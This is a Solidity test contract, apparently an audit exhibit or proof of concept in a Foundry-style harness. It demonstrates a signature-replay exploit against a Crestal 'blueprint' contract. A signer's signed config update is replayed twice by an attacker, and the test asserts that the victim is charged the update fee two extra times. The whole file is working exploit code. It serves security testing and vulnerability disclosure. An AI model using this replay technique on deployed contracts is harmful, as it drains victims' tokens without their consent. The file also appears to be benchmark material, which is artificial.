// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L06_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    string constant CONFIG = "updated-config-v1";
    string constant SERVER = "app.crestal.network";
    uint256 constant UPDATE_COST = 100e18;

    function exploit() internal override {
        address signer = vm.addr(PK);
        address attacker = address(0xB0B);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupSigner(signer);

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 requestID = _createAgent(signer, pid);

        bytes memory sig = _signConfig(pid);

        // legitimate update by signer
        vm.prank(signer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);

        uint256 balBefore = mockToken.balanceOf(signer);

        // attacker replays the same signature twice
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);
        vm.stopPrank();

        uint256 balAfter = mockToken.balanceOf(signer);
        assertEq(balBefore - balAfter, 2 * UPDATE_COST, "replay did not charge twice");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _setupSigner(address signer) private {
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address signer, bytes32 pid) private returns (bytes32) {
        vm.prank(signer);
        return blueprint.createAgentWithToken(pid, "proposal", workerAddress, "server", address(mockToken));
    }

    function _signConfig(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
